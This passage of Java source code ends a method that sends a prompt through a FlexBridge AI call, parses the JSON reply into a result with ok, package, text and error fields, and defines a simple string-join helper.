            String aiRaw = FlexBridge.aiAskRaw(a, prompt, "boost", ctx.toString());
            JSONObject aiObj = new JSONObject(aiRaw == null || aiRaw.trim().length() == 0 ? "{}" : aiRaw);
            out.put("ok", aiObj.optBoolean("ok", false) || aiObj.optString("text", "").length() > 0);
            out.put("pkg", pkg);
            out.put("text", aiObj.optString("text", ""));
            if (aiObj.has("error")) out.put("error", aiObj.optString("error", ""));
            return out.toString();
        } catch (Throwable t) {
            try { out.put("ok", false); out.put("error", String.valueOf(t)); } catch (Throwable ignored) {}
            return out.toString();
        }
    }

    private static String join(List<String> parts, String sep) {
        StringBuilder sb = new StringBuilder();
        for (int i = 0; i < parts.size(); i++) {
            if (i > 0) sb.append(sep);
            sb.append(parts.get(i));
        }
        return sb.toString();
    }
}
